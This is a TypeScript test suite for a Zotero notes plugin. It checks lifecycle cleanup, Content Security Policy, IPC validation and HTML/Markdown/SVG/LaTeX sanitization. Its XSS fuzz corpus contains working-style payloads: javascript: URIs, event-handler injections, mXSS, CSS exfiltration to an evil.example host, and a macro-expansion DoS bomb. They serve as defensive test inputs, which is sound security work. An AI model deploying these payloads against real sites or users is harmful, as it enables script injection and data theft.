import { existsSync, readdirSync, readFileSync, statSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import vm from "node:vm";
import { afterEach, describe, expect, it, vi } from "vitest";
import {
  cleanupPdfReaderInjections,
  jumpToPdfAnnotationDetailed,
} from "../../src/chrome/pdfAnnotationJump";
import { CodeMirrorEditorAdapter } from "../../src/editor/CodeMirrorEditorAdapter";
import {
  renderFlowchartSvg,
  renderSequenceSvg,
} from "../../src/editor/markdown/diagrams";
import { decodeHtmlEntity } from "../../src/editor/markdown/emoji";
import {
  renderMathToElement,
  renderMathToHtml,
} from "../../src/editor/markdown/math";
import { renderMermaidSvg } from "../../src/editor/markdown/mermaid";
import {
  normalizeSafeIframeSrc,
  renderMarkdownToSafeHtml,
  sanitizeDiagramSvg,
  sanitizeHtml,
  sanitizeInlineStyle,
} from "../../src/editor/markdown/sanitizer";
import {
  IPC_CHANNEL,
  isHostToIframeMessage,
  isIframeToHostMessage,
  isSafeExternalUrl,
} from "../../src/shared/ipc";

const REPO_ROOT = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  "../..",
);

function collectTsFiles(dir: string): string[] {
  const results: string[] = [];
  for (const entry of readdirSync(dir)) {
    const full = path.join(dir, entry);
    const st = statSync(full);
    if (st.isDirectory()) {
      results.push(...collectTsFiles(full));
    } else if (full.endsWith(".ts")) {
      results.push(full);
    }
  }
  return results;
}

function parseCspDirectives(html: string): Map<string, string[]> {
  const doc = new DOMParser().parseFromString(html, "text/html");
  const meta = doc.querySelector('meta[http-equiv="Content-Security-Policy"]');
  expect(meta).not.toBeNull();
  const content = meta!.getAttribute("content") ?? "";
  const map = new Map<string, string[]>();
  for (const part of content.split(";")) {
    const trimmed = part.trim();
    if (!trimmed) {
      continue;
    }
    const [directive, ...tokens] = trimmed.split(/\s+/);
    map.set(directive.toLowerCase(), tokens);
  }
  return map;
}

describe("REQ-25: Zotero 7 & 8 Bootstrapped Lifecycle & Sandboxed Security Host", () => {
  const originalZotero = (globalThis as Record<string, unknown>).Zotero;

  afterEach(() => {
    document.body.textContent = "";
    if (originalZotero === undefined) {
      delete (globalThis as Record<string, unknown>).Zotero;
    } else {
      (globalThis as Record<string, unknown>).Zotero = originalZotero;
    }
  });

  describe("AC1: Bootstrapped .xpi packaging & zero-leak hot enable/disable lifecycle", () => {
    it("ships a valid Zotero 7 & 8+ manifest.json with existing icon assets", () => {
      const manifestRaw = readFileSync(
        path.join(REPO_ROOT, "addon/manifest.json"),
        "utf8",
      );
      const manifest = JSON.parse(manifestRaw) as {
        manifest_version: number;
        icons: Record<string, string>;
        applications: {
          zotero: {
            id: string;
            strict_min_version: string;
            strict_max_version: string;
          };
        };
      };

      expect(manifest.manifest_version).toBe(2);
      expect(manifest.applications.zotero.strict_min_version).toBe("7.0");
      expect(
        Number.parseInt(manifest.applications.zotero.strict_max_version, 10),
      ).toBeGreaterThanOrEqual(8);

      for (const iconPath of Object.values(manifest.icons)) {
        expect(existsSync(path.join(REPO_ROOT, "addon", iconPath))).toBe(true);
      }
    });

    it("executes bootstrap.js across startup, hot disable, error rollback, re-enable, and APP_SHUTDOWN with zero leaked handles", async () => {
      const rawBootstrap = readFileSync(
        path.join(REPO_ROOT, "addon/bootstrap.js"),
        "utf8",
      )
        .replaceAll("__addonRef__", "prismnotes")
        .replaceAll("__addonInstance__", "PrismNotes");

      const chromeHandles: Array<{ destruct: ReturnType<typeof vi.fn> }> = [];
      const resourceSubstitutions = new Map<string, unknown>();
      const setSubstitutionWithFlags = vi.fn(
        (host: string, uri: unknown, flags: number) => {
          resourceSubstitutions.set(host, { uri, flags });
        },
      );
      const setSubstitution = vi.fn((host: string, uri: unknown) => {
        if (uri === null) {
          resourceSubstitutions.delete(host);
        } else {
          resourceSubstitutions.set(host, { uri, flags: 0 });
        }
      });

      const onStartup = vi.fn(async () => undefined);
      const onMainWindowLoad = vi.fn(async () => undefined);
      const onMainWindowUnload = vi.fn(async () => undefined);
      const onAppShutdown = vi.fn(async () => undefined);
      const onShutdown = vi.fn(async () => undefined);

      const loadSubScriptWithOptions = vi.fn(
        (
          _uri: string,
          opts: { target: Record<string, unknown>; ignoreCache?: boolean },
        ) => {
          expect(opts.ignoreCache).toBe(true);
          sandbox.Zotero.PrismNotes = {
            hooks: {
              onStartup,
              onMainWindowLoad,
              onMainWindowUnload,
              onAppShutdown,
              onShutdown,
            },
          };
        },
      );

      const sandbox: Record<string, unknown> & {
        Zotero: Record<string, unknown>;
      } = {
        APP_STARTUP: 1,
        APP_SHUTDOWN: 2,
        ADDON_ENABLE: 3,
        ADDON_DISABLE: 4,
        ADDON_INSTALL: 5,
        ADDON_UNINSTALL: 6,
        ADDON_UPGRADE: 7,
        Zotero: {},
        Services: {
          io: {
            newURI: (spec: string) => ({ spec }),
            getProtocolHandler: (scheme: string) => {
              expect(scheme).toBe("resource");
              return {
                QueryInterface: () => ({
                  ALLOW_CONTENT_ACCESS: 1,
                  setSubstitutionWithFlags,
                  setSubstitution,
                }),
              };
            },
          },
          scriptloader: {
            loadSubScriptWithOptions,
          },
        },
        Components: {
          interfaces: {
            amIAddonManagerStartup: "amIAddonManagerStartup",
            nsIResProtocolHandler: "nsIResProtocolHandler",
          },
          classes: {
            "@mozilla.org/addons/addon-manager-startup;1": {
              getService: () => ({
                registerChrome: vi.fn(() => {
                  const handle = { destruct: vi.fn() };
                  chromeHandles.push(handle);
                  return handle;
                }),
              }),
            },
          },
        },
      };

      const context = vm.createContext(sandbox);
      vm.runInContext(rawBootstrap, context);

      const api = context as unknown as {
        install: (data: unknown, reason: number) => void;
        startup: (
          data: { id: string; version: string; rootURI: string },
          reason: number,
        ) => Promise<void>;
        onMainWindowLoad: (
          data: { window: unknown },
          reason: number,
        ) => Promise<void>;
        onMainWindowUnload: (
          data: { window: unknown },
          reason: number,
        ) => Promise<void>;
        shutdown: (data: unknown, reason: number) => Promise<void>;
        uninstall: (data: unknown, reason: number) => Promise<void>;
      };

      expect(typeof api.install).toBe("function");
      expect(typeof api.startup).toBe("function");
      expect(typeof api.onMainWindowLoad).toBe("function");
      expect(typeof api.onMainWindowUnload).toBe("function");
      expect(typeof api.shutdown).toBe("function");
      expect(typeof api.uninstall).toBe("function");

      // 1. Initial startup registers chrome + content-accessible resource:// + loads uncached script
      await api.startup(
        {
          id: "prism-notes@lemingshen.github.io",
          version: "0.1.0",
          rootURI: "jar:file:///mock/prism-notes.xpi!/",
        },
        1,
      );
      expect(chromeHandles).toHaveLength(1);
      expect(resourceSubstitutions.has("prismnotes")).toBe(true);
      expect(setSubstitutionWithFlags).toHaveBeenCalledWith(
        "prismnotes",
        { spec: "jar:file:///mock/prism-notes.xpi!/content/" },
        1,
      );
      expect(onStartup).toHaveBeenCalledTimes(1);

      // 2. Main window lifecycle delegates cleanly
      const mockWin = { id: "main-1" };
      await api.onMainWindowLoad({ window: mockWin }, 9);
      await api.onMainWindowUnload({ window: mockWin }, 10);
      expect(onMainWindowLoad).toHaveBeenCalledWith(mockWin);
      expect(onMainWindowUnload).toHaveBeenCalledWith(mockWin);

      // 3. Hot disable (`ADDON_DISABLE`) tears down even if onShutdown throws
      onShutdown.mockRejectedValueOnce(new Error("simulated teardown error"));
      await expect(api.shutdown({}, 4)).rejects.toThrow(
        "simulated teardown error",
      );
      expect(resourceSubstitutions.has("prismnotes")).toBe(false);
      expect(chromeHandles[0].destruct).toHaveBeenCalledTimes(1);

      // 4. Hot re-enable (`ADDON_ENABLE`) cleanly re-registers everything
      onShutdown.mockResolvedValue(undefined);
      await api.startup(
        {
          id: "prism-notes@lemingshen.github.io",
          version: "0.1.0",
          rootURI: "jar:file:///mock/prism-notes.xpi!/",
        },
        3,
      );
      expect(chromeHandles).toHaveLength(2);
      expect(resourceSubstitutions.has("prismnotes")).toBe(true);

      // 5. APP_SHUTDOWN calls onAppShutdown() for clean SQLite flush and returns early
      await api.shutdown({}, 2);
      expect(onAppShutdown).toHaveBeenCalledTimes(1);
      expect(chromeHandles[1].destruct).not.toHaveBeenCalled();

      // 6. Startup error rolls back chrome handle and resource:// protocol
      onStartup.mockRejectedValueOnce(new Error("startup failure"));
      await expect(
        api.startup(
          {
            id: "prism-notes@lemingshen.github.io",
            version: "0.1.0",
            rootURI: "jar:file:///mock/prism-notes.xpi!/",
          },
          7,
        ),
      ).rejects.toThrow("startup failure");
      expect(chromeHandles[1].destruct).toHaveBeenCalledTimes(1);
      expect(chromeHandles[2].destruct).toHaveBeenCalledTimes(1);
      expect(resourceSubstitutions.has("prismnotes")).toBe(false);
    });

    it("removes all injected PDF reader <style> tags and overlay elements via cleanupPdfReaderInjections()", async () => {
      const pdfDoc = document.implementation.createHTMLDocument("pdf");
      const readerDoc = document.implementation.createHTMLDocument("reader");
      const viewerContainer = pdfDoc.createElement("div");
      viewerContainer.id = "viewerContainer";
      const pageDiv = pdfDoc.createElement("div");
      pageDiv.className = "page";
      viewerContainer.appendChild(pageDiv);
      pdfDoc.body.appendChild(viewerContainer);

      const sidebarCard = readerDoc.createElement("div");
      sidebarCard.dataset.annotationId = "ANN1";
      sidebarCard.className = "prism-sidebar-annotation-blink";
      readerDoc.body.appendChild(sidebarCard);

      const fakePdfWin = {
        document: pdfDoc,
        setTimeout: window.setTimeout.bind(window),
        clearTimeout: window.clearTimeout.bind(window),
        matchMedia: () => ({ matches: true }),
        PDFViewerApplication: {
          pdfViewer: {
            _pages: [{ div: pageDiv }],
            scrollPageIntoView: vi.fn(),
          },
        },
      };

      const fakeReader = {
        itemID: 500,
        tabID: "tab-500",
        _iframeWindow: {
          document: readerDoc,
          setTimeout: window.setTimeout.bind(window),
          clearTimeout: window.clearTimeout.bind(window),
        },
        _internalReader: {
          _primaryView: {
            _iframeWindow: fakePdfWin,
            _getPage: () => ({ pageIndex: 0 }),
          },
          _state: { annotations: [] },
          navigate: vi.fn(),
        },
      };

      (globalThis as Record<string, unknown>).Zotero = {
        Libraries: { userLibraryID: 1 },
        Items: {
          getByLibraryAndKeyAsync: async (_lib: number, key: string) => {
            if (key === "ATT12345") {
              return {
                id: 500,
                key: "ATT12345",
                libraryID: 1,
                deleted: false,
                isAttachment: () => true,
                getFilePathAsync: async () => "/tmp/test.pdf",
              };
            }
            return false;
          },
        },
        Reader: {
          _readers: [fakeReader],
          getByTabID: () => fakeReader,
        },
        Prefs: {
          get: () => "",
        },
        getMainWindows: () => [],
        getMainWindow: () => null,
      };

      // Trigger a deleted-annotation jump so both blink style, overlay, and reader toast style are injected
      await jumpToPdfAnnotationDetailed(
        "zotero://open-pdf/library/items/ATT12345?page=1&annotation=GONE9999",
        { showReaderOverlayToast: true },
      );

      expect(pdfDoc.getElementById("prism-pdf-blink-style")).not.toBeNull();
      expect(
        readerDoc.getElementById("prism-pdf-toast-style") ||
          pdfDoc.getElementById("prism-pdf-toast-style"),
      ).not.toBeNull();

      // Simulate plugin hot disable cleanup
      cleanupPdfReaderInjections();

      expect(pdfDoc.getElementById("prism-pdf-blink-style")).toBeNull();
      expect(pdfDoc.getElementById("prism-pdf-toast-style")).toBeNull();
      expect(pdfDoc.querySelector(".prism-pdf-blink-layer")).toBeNull();
      expect(pdfDoc.querySelector(".prism-pdf-viewport-toast")).toBeNull();
      expect(
        readerDoc.getElementById("prism-pdf-sidebar-blink-style"),
      ).toBeNull();
      expect(readerDoc.getElementById("prism-pdf-toast-style")).toBeNull();
      expect(readerDoc.querySelector(".prism-pdf-viewport-toast")).toBeNull();
      expect(
        sidebarCard.classList.contains("prism-sidebar-annotation-blink"),
      ).toBe(false);
    });

    it("avoids leaky Zotero.addShutdownListener calls and wires complete shutdown teardown in src/hooks.ts", () => {
      const hooksSrc = readFileSync(
        path.join(REPO_ROOT, "src/hooks.ts"),
        "utf8",
      );
      expect(hooksSrc).not.toMatch(/\baddShutdownListener\s*\(/);
      expect(hooksSrc).toContain("async function onAppShutdown()");
      expect(hooksSrc).toContain("async function onShutdown()");
      expect(hooksSrc).toContain("await flushAllNoteHosts()");
      expect(hooksSrc).toContain("unregisterPreferencePane()");
      expect(hooksSrc).toContain("unregisterTemplateMenus()");
      expect(hooksSrc).toContain("stopNoteSyncBus()");
      expect(hooksSrc).toContain("stopUpdateChecker()");
      expect(hooksSrc).toContain("stopTemplateSyncService()");
      expect(hooksSrc).toContain(
        "unregisterDefaultTemplateAutoApplyObserver()",
      );
      expect(hooksSrc).toContain("cleanupPdfReaderInjections()");
      expect(hooksSrc).toContain("clearLinkPreviewCache()");
      expect(hooksSrc).toContain("closeAllStandaloneNoteWindows()");
      expect(hooksSrc).toContain("closeTemplateGalleryWindow()");
      expect(hooksSrc).toContain("closeSaveTemplateDialogWindow()");
    });
  });

  describe("AC2: Sandboxed iframe isolation & strict Content Security Policy (CSP)", () => {
    it("enforces strict CSP across editor, gallery, and saveTemplate sandboxed HTML hosts", () => {
      const editorCsp = parseCspDirectives(
        readFileSync(
          path.join(REPO_ROOT, "addon/content/editor/index.html"),
          "utf8",
        ),
      );
      expect(editorCsp.get("default-src")).toEqual(["'self'"]);
      expect(editorCsp.get("script-src")).toEqual(["'self'"]);
      expect(editorCsp.get("style-src")).toEqual(["'self'", "'unsafe-inline'"]);
      expect(editorCsp.get("img-src")).toEqual(
        expect.arrayContaining(["'self'", "data:", "blob:", "zotero:"]),
      );
      expect(editorCsp.get("connect-src")).toEqual(["'none'"]);
      expect(editorCsp.get("object-src")).toEqual(["'none'"]);
      expect(editorCsp.get("base-uri")).toEqual(["'none'"]);
      expect(editorCsp.get("form-action")).toEqual(["'none'"]);
      expect(editorCsp.get("worker-src")).toEqual(["'none'"]);
      // Never allow unsafe-eval or unsafe-inline in script-src
      expect(editorCsp.get("script-src")).not.toContain("'unsafe-inline'");
      expect(editorCsp.get("script-src")).not.toContain("'unsafe-eval'");

      for (const relPath of [
        "addon/content/gallery/index.html",
        "addon/content/saveTemplate/index.html",
      ]) {
        const csp = parseCspDirectives(
          readFileSync(path.join(REPO_ROOT, relPath), "utf8"),
        );
        expect(csp.get("default-src")).toEqual(["'self'"]);
        expect(csp.get("script-src")).toEqual(["'self'"]);
        expect(csp.get("connect-src")).toEqual(["'none'"]);
        expect(csp.get("object-src")).toEqual(["'none'"]);
        expect(csp.get("base-uri")).toEqual(["'none'"]);
        expect(csp.get("form-action")).toEqual(["'none'"]);
        expect(csp.get("frame-src")).toEqual(["'none'"]);
      }
    });

    it("enforces zero innerHTML assignments, zero eval/Function, and zero privileged Zotero/XPCOM references inside src/editor/", () => {
      const allSrcFiles = collectTsFiles(path.join(REPO_ROOT, "src"));
      for (const filePath of allSrcFiles) {
        const src = readFileSync(filePath, "utf8");
        expect(
          src,
          `Disallowed innerHTML assignment in ${filePath}`,
        ).not.toMatch(/\.innerHTML\s*=/);
        expect(src, `Disallowed insertAdjacentHTML in ${filePath}`).not.toMatch(
          /\.insertAdjacentHTML\s*\(/,
        );
        expect(src, `Disallowed document.write in ${filePath}`).not.toMatch(
          /document\.write\s*\(/,
        );
      }

      const editorFiles = collectTsFiles(path.join(REPO_ROOT, "src/editor"));
      for (const filePath of editorFiles) {
        const src = readFileSync(filePath, "utf8");
        expect(
          src,
          `Privileged API leaked into sandboxed editor file ${filePath}`,
        ).not.toMatch(
          /\b(?:Zotero|Services|Components|ChromeUtils)\.[A-Za-z_$]/,
        );
        expect(
          src,
          `Dynamic code execution in sandboxed editor file ${filePath}`,
        ).not.toMatch(/\beval\s*\(|new\s+Function\s*\(/);
      }
    });

    it("rejects control-character external URLs and mismatched NOTE_SAVE instanceIds at the IPC boundary", () => {
      expect(isSafeExternalUrl("https://example.com/paper")).toBe(true);
      expect(isSafeExternalUrl("http://localhost:8080/test")).toBe(true);
      expect(isSafeExternalUrl("https://example.com/\tfoo")).toBe(false);
      expect(isSafeExternalUrl("https://example.com/\nfoo")).toBe(false);
      expect(isSafeExternalUrl('https://example.com/"onclick=alert(1)')).toBe(
        false,
      );
      expect(isSafeExternalUrl("javascript:alert(1)")).toBe(false);
      expect(
        isSafeExternalUrl("chrome://zotero/content/zoteroPane.xhtml"),
      ).toBe(false);
      expect(isSafeExternalUrl("resource://prismnotes/editor/index.html")).toBe(
        false,
      );

      expect(
        isIframeToHostMessage(
          {
            channel: IPC_CHANNEL,
            instanceId: "win-A",
            type: "NOTE_SAVE",
            payload: {
              noteId: 12,
              html: "<p>hi</p>",
              rawHash: "abc",
              instanceId: "win-B",
            },
          },
          "win-A",
        ),
      ).toBe(false);

      expect(
        isHostToIframeMessage(
          {
            channel: IPC_CHANNEL,
            instanceId: "win-A",
            type: "THEME_UPDATE",
            payload: {
              theme: "dark",
              surfaceColors: { bg: "#1e1e1e", unexpected: "bad" },
            },
          },
          "win-A",
        ),
      ).toBe(false);
    });
  });

  describe("AC3: OWASP XSS Filter Evasion Fuzz Corpus (HTML, Markdown, Schemes, LaTeX, Mermaid SVG)", () => {
    const OWASP_XSS_PAYLOADS: Array<{ name: string; input: string }> = [
      {
        name: "Basic <script> tag",
        input: "<script>alert('XSS')</script>Hello",
      },
      {
        name: "Mixed-case <ScRiPt> with whitespace",
        input: "<ScRiPt >alert(1)</ScRiPt>",
      },
      {
        name: "Image onerror without quotes",
        input: "<img src=x onerror=alert(1)>",
      },
      {
        name: "Image javascript: src",
        input: '<img src="javascript:alert(1)">',
      },
      {
        name: "Image tab-obfuscated java&#x09;script:",
        input: '<img src="java&#x09;script:alert(1)">',
      },
      {
        name: "Link tab-obfuscated java&#x09;script:",
        input: '<a href="java&#x09;script:alert(1)">click</a>',
      },
      {
        name: "Link newline-obfuscated java&#x0A;script:",
        input: '<a href="java&#x0A;script:alert(1)">click</a>',
      },
      {
        name: "Link CR-obfuscated java&#x0D;script:",
        input: '<a href="java&#x0D;script:alert(1)">click</a>',
      },
      {
        name: "Link C0 control-prefix &#x01;javascript:",
        input: '<a href="&#x01;javascript:alert(1)">click</a>',
      },
      {
        name: "Link vbscript: scheme",
        input: '<a href="vbscript:msgbox(1)">click</a>',
      },
      {
        name: "Link data:text/html payload",
        input: '<a href="data:text/html,<script>alert(1)</script>">click</a>',
      },
      {
        name: "Link chrome:// privileged URI",
        input: '<a href="chrome://zotero/content/zoteroPane.xhtml">chrome</a>',
      },
      {
        name: "Link file:// local filesystem URI",
        input: '<a href="file:///etc/passwd">passwd</a>',
      },
      {
        name: "Link resource:// plugin URI",
        input: '<a href="resource://prismnotes/editor/index.html">res</a>',
      },
      {
        name: "Markdown link javascript: scheme",
        input: "[Click me](javascript:alert(1))",
      },
      {
        name: "Markdown link entity-obfuscated javascript:",
        input: "[Click me](java&#x09;script:alert(1))",
      },
      {
        name: "Markdown image data:image/svg+xml",
        input:
          "![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+)",
      },
      {
        name: "Inline <svg onload>",
        input: '<svg onload="alert(1)"><circle r="10"/></svg>',
      },
      {
        name: "SVG <script> + <foreignObject> mXSS",
        input:
          "<svg><desc><script>alert(1)</script></desc><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
      },
      {
        name: "MathML mXSS payload",
        input:
          "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>",
      },
      {
        name: "<details open ontoggle>",
        input:
          '<details open ontoggle="alert(1)"><summary>Open</summary>Body</details>',
      },
      {
        name: "<iframe srcdoc> script injection",
        input:
          '<iframe src="https://example.com" srcdoc="<script>alert(1)</script>"></iframe>',
      },
      {
        name: "<iframe javascript:>",
        input: '<iframe src="javascript:alert(1)"></iframe>',
      },
      {
        name: "<iframe control-char URL>",
        input: '<iframe src="&#x09;https://evil.example/x"></iframe>',
      },
      {
        name: "<object> / <embed> / <applet>",
        input:
          '<object data="javascript:alert(1)"></object><embed src="javascript:alert(1)">',
      },
      {
        name: "<form> + <button formaction>",
        input:
          '<form action="https://evil.example"><button formaction="javascript:alert(1)">Go</button></form>',
      },
      {
        name: "<base href> hijacking",
        input: '<base href="https://evil.example/"><a href="relative">x</a>',
      },
      {
        name: "<meta http-equiv=refresh>",
        input:
          '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
      },
      {
        name: "<style> CSS exfiltration",
        input:
          "<style>body{background:url(https://evil.example/steal)}</style>",
      },
      {
        name: "Inline style expression() / url() / comment bypass",
        input:
          '<p style="background:u/*x*/rl(javascript:alert(1)); width:expression(alert(1)); -moz-binding:url(x.xml#xss)">Hi</p>',
      },
      {
        name: "Blockquote cite javascript:",
        input:
          '<blockquote cite="javascript:alert(1)"><p>Quoted</p></blockquote>',
      },
      {
        name: "Video poster javascript: & autoplay",
        input:
          '<video src="https://example.com/v.mp4" poster="javascript:alert(1)" autoplay onplay="alert(1)"></video>',
      },
      {
        name: "Body / marquee / input autofocus onfocus",
        input:
          '<input type="text" autofocus onfocus="alert(1)"><div onanimationstart="alert(1)">x</div>',
      },
    ];

    it.each(OWASP_XSS_PAYLOADS)(
      "neutralizes OWASP XSS vector: $name",
      ({ input }) => {
        const rendered = renderMarkdownToSafeHtml(input);
        const direct = sanitizeHtml(input);

        for (const output of [rendered, direct]) {
          const doc = new DOMParser().parseFromString(output, "text/html");
          expect(
            doc.querySelector(
              "script, object, embed, form, base, meta, style, svg, math, applet",
            ),
          ).toBeNull();

          for (const el of Array.from(doc.querySelectorAll("*"))) {
            for (const attr of Array.from(el.attributes)) {
              const name = attr.name.toLowerCase();
              const val = attr.value.toLowerCase();
              expect(name.startsWith("on"), `Leaked event attr ${name}`).toBe(
                false,
              );
              expect(name).not.toBe("srcdoc");
              expect(name).not.toBe("formaction");
              if (
                name === "href" ||
                name === "src" ||
                name === "cite" ||
                name === "poster"
              ) {
                const compact = val.replace(/\s+/g, "");
                expect(compact).not.toContain("javascript:");
                expect(compact).not.toContain("vbscript:");
                expect(compact).not.toContain("data:text/html");
                expect(compact).not.toContain("data:image/svg+xml");
                expect(compact).not.toContain("chrome://");
                expect(compact).not.toContain("file://");
                expect(compact).not.toContain("resource://");
              }
            }
          }
        }
      },
    );

    it("sanitizes Mermaid, Flowchart, and Sequence SVG diagrams against SVG XSS vectors", () => {
      const maliciousMermaid = [
        "graph TD",
        '  A["<img src=x onerror=alert(1)>"] --> B["<script>alert(1)</script>"]',
        '  click A "javascript:alert(1)"',
      ].join("\n");
      const safeMermaid = sanitizeDiagramSvg(
        renderMermaidSvg(maliciousMermaid),
      );
      const mermaidDoc = new DOMParser().parseFromString(
        safeMermaid,
        "text/html",
      );
      expect(mermaidDoc.querySelector("svg")).not.toBeNull();
      expect(mermaidDoc.querySelector("script, img, a")).toBeNull();
      for (const el of Array.from(mermaidDoc.querySelectorAll("*"))) {
        for (const attr of Array.from(el.attributes)) {
          expect(attr.name.toLowerCase().startsWith("on")).toBe(false);
          expect(attr.value.toLowerCase()).not.toContain("javascript:");
        }
      }

      const safeFlow = sanitizeDiagramSvg(
        renderFlowchartSvg(
          "st=>start: <script>alert(1)</script>\ne=>end: OK\nst->e",
        ),
      );
      const flowDoc = new DOMParser().parseFromString(safeFlow, "text/html");
      expect(flowDoc.querySelector("svg")).not.toBeNull();
      expect(flowDoc.querySelector("script, img")).toBeNull();

      const safeSeq = sanitizeDiagramSvg(
        renderSequenceSvg("Alice->Bob: <img src=x onerror=alert(1)>"),
      );
      const seqDoc = new DOMParser().parseFromString(safeSeq, "text/html");
      expect(seqDoc.querySelector("svg")).not.toBeNull();
      expect(seqDoc.querySelector("script, img")).toBeNull();

      // Direct hostile SVG markup passed to sanitizeDiagramSvg()
      const hostileSvg = [
        '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">',
        "  <script>alert(1)</script>",
        '  <foreignObject><body onload="alert(1)"><script>alert(2)</script></body></foreignObject>',
        '  <a xlink:href="javascript:alert(1)"><text>bad</text></a>',
        '  <use href="data:image/svg+xml;base64,PHN2Zy8+"/>',
        '  <animate onbegin="alert(1)" attributeName="x" from="0" to="10"/>',
        '  <set attributeName="href" to="javascript:alert(1)"/>',
        '  <style>@import url("https://evil.example/x.css");</style>',
        '  <rect x="0" y="0" width="100" height="40" onclick="alert(1)"/>',
        "</svg>",
      ].join("");

      const cleanedSvg = sanitizeDiagramSvg(hostileSvg);
      const svgDoc = new DOMParser().parseFromString(cleanedSvg, "text/html");
      expect(
        svgDoc.querySelector(
          "script, foreignObject, a, use, animate, set, style, image, iframe",
        ),
      ).toBeNull();
      expect(svgDoc.querySelector("rect")).not.toBeNull();
      for (const el of Array.from(svgDoc.querySelectorAll("*"))) {
        for (const attr of Array.from(el.attributes)) {
          expect(attr.name.toLowerCase().startsWith("on")).toBe(false);
          expect(attr.name.toLowerCase()).not.toBe("href");
          expect(attr.name.toLowerCase()).not.toBe("xlink:href");
        }
      }
    });

    it("blocks KaTeX trust-dependent XSS commands and bounds macro-expansion DoS bombs", () => {
      const container = document.createElement("div");
      renderMathToElement(
        "\\href{javascript:alert(1)}{click}",
        container,
        false,
      );
      expect(container.querySelector("a, [href]")).toBeNull();
      expect(container.querySelector("script")).toBeNull();

      const htmlClassOut = renderMathToHtml(
        "\\htmlClass{evil}{x} + \\url{javascript:alert(1)}",
        false,
      );
      const katexDoc = new DOMParser().parseFromString(
        htmlClassOut,
        "text/html",
      );
      expect(katexDoc.querySelector("a, [href], .evil")).toBeNull();

      // Exponential macro expansion DoS bomb must abort gracefully under maxExpand
      const bombContainer = document.createElement("div");
      const bombRes = renderMathToElement(
        "\\def\\a{\\a\\a}\\a",
        bombContainer,
        true,
      );
      expect(bombRes.ok).toBe(false);
      expect(bombContainer.querySelector(".prism-math-error")).not.toBeNull();
    });

    it("decodes HTML entities without innerHTML and preserves valid Zotero deep links, images, and sandboxed embeds", () => {
      expect(decodeHtmlEntity("&copy;")).toBe("©");
      expect(decodeHtmlEntity("&#x2192;")).toBe("→");
      expect(decodeHtmlEntity("<script>alert(1)</script>")).toBeNull();

      expect(sanitizeInlineStyle("color: #2563eb; padding: 4px 8px")).toBe(
        "color: #2563eb; padding: 4px 8px",
      );
      expect(sanitizeInlineStyle("color: red; /*comment*/")).toBe("");
      expect(normalizeSafeIframeSrc("https://www.desmos.com/calculator")).toBe(
        "https://www.desmos.com/calculator",
      );
      expect(normalizeSafeIframeSrc("https://evil.com/\tbad")).toBeNull();

      const legitimate = [
        "# Safe Academic Note",
        "",
        "> Quote [(Vaswani et al., 2017, p. 1)](zotero://open-pdf/library/items/ABCD1234?page=1&annotation=XYZ98765#color=ffd400)",
        "",
        "![Diagram](zotero://note-image/IMG12345)",
        "",
        "[Select item](zotero://select/groups/42/items/ITEM9999)",
        "",
        '<iframe src="https://www.desmos.com/calculator" width="600" height="400"></iframe>',
      ].join("\n");

      const safeHtml = renderMarkdownToSafeHtml(legitimate);
      const doc = new DOMParser().parseFromString(safeHtml, "text/html");
      const pdfLink = doc.querySelector('a[href^="zotero://open-pdf/"]');
      expect(pdfLink?.getAttribute("href")).toBe(
        "zotero://open-pdf/library/items/ABCD1234?page=1&annotation=XYZ98765#color=ffd400",
      );
      const selectLink = doc.querySelector('a[href^="zotero://select/"]');
      expect(selectLink?.getAttribute("href")).toBe(
        "zotero://select/groups/42/items/ITEM9999",
      );
      const img = doc.querySelector("img");
      expect(img?.getAttribute("data-attachment-key")).toBe("IMG12345");
      expect(img?.hasAttribute("src")).toBe(false);
      const iframe = doc.querySelector("iframe");
      expect(iframe?.getAttribute("src")).toBe(
        "https://www.desmos.com/calculator",
      );
      expect(iframe?.getAttribute("sandbox")).toContain("allow-scripts");
    });

    it("renders a calm Sanitized security shield callout in Live Render Mode for blocked HTML tags while keeping fenced code examples untouched", async () => {
      const mountEl = document.createElement("div");
      document.body.appendChild(mountEl);

      const adapter = new CodeMirrorEditorAdapter();
      await adapter.mount(mountEl, { mode: "live", theme: "dark" });

      adapter.setMarkdown(
        [
          "# Security Showcase",
          "",
          "<script>alert('xss')</script>",
          "",
          '<iframe src="javascript:alert(1)"></iframe>',
          "",
          "```html",
          "<script>console.log('literal example')</script>",
          "```",
        ].join("\n"),
      );

      // No executable script elements ever exist in the live DOM
      expect(mountEl.querySelector("script")).toBeNull();
      const blockedCards = Array.from(
        mountEl.querySelectorAll(".prism-html-blocked"),
      );
      expect(blockedCards.length).toBe(2);
      expect(blockedCards[0].textContent).toContain("Sanitized");
      expect(blockedCards[0].textContent).toContain("<script>");
      expect(blockedCards[1].textContent).toContain("Sanitized");
      expect(blockedCards[1].textContent).toContain("iframe");

      // Fenced HTML code example stays rendered as syntax-highlighted code, not blocked
      const codeBlocks = mountEl.querySelectorAll(".prism-code-block");
      expect(codeBlocks.length).toBe(1);
      expect(codeBlocks[0].textContent).toContain("literal example");

      adapter.destroy();
      mountEl.remove();
    });
  });
});
